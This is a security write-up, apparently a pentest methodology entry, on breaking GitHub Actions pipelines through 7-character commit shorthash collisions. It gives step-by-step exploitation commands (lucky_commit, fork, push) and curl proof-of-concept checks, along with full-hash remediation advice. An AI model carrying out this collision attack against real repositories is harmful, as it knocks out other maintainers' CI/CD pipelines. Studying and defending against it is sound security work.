# CI/CD Pipeline DoS via Git Commit Shorthash Collision

## Overview

GitHub Actions workflow files that pin action dependencies using 7-character commit shorthashes are vulnerable. Shorthash space is only 16^7 (~268 million values), brute-forceable in ~2 minutes with `lucky-commit`. Attacker crafts colliding commit, pushes to fork — because GitHub shares commits across fork namespaces, shorthash becomes ambiguous and tarball resolution fails with 404, breaking every pipeline referencing that shorthash.

## Indicators of Vulnerability

- Workflow files pin action dependencies with 7-character shorthashes:
  ```yaml
  # Vulnerable: abbreviated shorthash
  uses: example-org/example-action/cli@76ff57a
  ```
- Platform resolves forks into parent repository's commit namespace (GitHub does this by design)
- Tarball endpoint accepts abbreviated refs:
  ```
  GET /repos/example-org/example-action/tarball/76ff57a
  ```
- Action is widely referenced — increases blast radius

## Exploitation Methodology

1. **Identify target shorthash** from `uses:` directives in public workflow files. 7-character hex prefix (e.g., `76ff57a`) is collision target.

2. **Clone referenced repository:**
   ```bash
   git clone https://github.com/example-org/example-action.git
   cd example-action
   ```

3. **Craft colliding commit** with `lucky-commit`:
   ```bash
   cargo install lucky_commit
   lucky_commit 76ff57a   # ~2 minutes on modern laptop; modifies HEAD commit in place
   ```

4. **Fork target repository** (no write access to original required):
   ```
   Fork: example-org/example-action → attacker-account/example-action
   ```

5. **Push colliding commit** to fork:
   ```bash
   git push attacker-fork HEAD:refs/heads/collision-branch
   ```

6. **Verify ambiguity:**
   ```
   GET https://api.github.com/repos/example-org/example-action/tarball/76ff57a
   ```
   Successful collision returns `404 Not Found` instead of `302 Found`.

7. **All pipelines referencing shorthash now fail** — CI/CD cannot resolve dependency.

## Example Requests and Responses

### Pre-collision: Tarball resolves

```http
GET /repos/example-org/example-action/tarball/76ff57a HTTP/1.1
Host: api.github.com
Authorization: token <pat>
Accept: application/vnd.github+json
```

```http
HTTP/1.1 302 Found
Location: https://codeload.github.com/example-org/example-action/legacy.tar.gz/76ff57a6c3d817840574a98950b0c7bc4e8a13a8
```

### Post-collision: Tarball resolution fails

```http
GET /repos/example-org/example-action/tarball/76ff57a HTTP/1.1
Host: api.github.com
Authorization: token <pat>
Accept: application/vnd.github+json
```

```http
HTTP/1.1 404 Not Found

{
  "message": "No commit found for SHA: 76ff57a",
  "documentation_url": "https://docs.github.com/..."
}
```

### Failing workflow run

```
Run example-org/example-action/cli@76ff57a
Error: Unable to resolve action `example-org/example-action/cli@76ff57a`,
       unable to find version `76ff57a`
```

### Remediated workflow (full hash pin)

```yaml
# Fixed: full 40-character hash — 16^40 possibilities, collision-resistant
- uses: example-org/example-action/cli@76ff57a6c3d817840574a98950b0c7bc4e8a13a8
```

## Validation and Impact Demonstration

**CONFIRM**

```bash
# Check for widespread shorthash usage
curl -s "https://api.github.com/search/code?q=example-org/example-action+@76ff57a" \
  -H "Authorization: token <pat>" | jq '.total_count'

# Confirm tarball currently resolves (pre-collision)
curl -sI "https://api.github.com/repos/example-org/example-action/tarball/76ff57a" \
  -H "Authorization: token <pat>" | grep -E "^HTTP|^Location"
# Expected: HTTP/2 302
```

**EXPLOIT** (use private fork + test action you control to minimize collateral damage)

```bash
git clone https://github.com/your-account/test-action.git
cd test-action
lucky_commit <your-test-shorthash>
git push your-fork HEAD:collision-test
```

**POC**

```bash
curl -sI "https://api.github.com/repos/example-org/example-action/tarball/76ff57a" \
  -H "Authorization: token <pat>" | grep "^HTTP"
# Expected: HTTP/2 404 — shorthash ambiguous, pipeline DoS confirmed
```

Trigger workflow referencing affected shorthash; capture build log with resolution failure.

## Key Takeaways

- 7-character hex space (~268M values) is brute-forceable in minutes with `lucky-commit`.
- Fork namespace sharing (commits in fork visible under parent repo) is the enabling condition.
- No write access to target repo required — only fork creation.
- Shorthash collisions also arise naturally as repos grow (birthday paradox: ~19,000 commits → 50% chance of accidental collision).
- Remediation: pin to full 40-character SHA-1. Check GitHub Actions workflows, Dockerfile `FROM`, `npm-shrinkwrap.json`, and `composer.lock` for shorthash pinning.
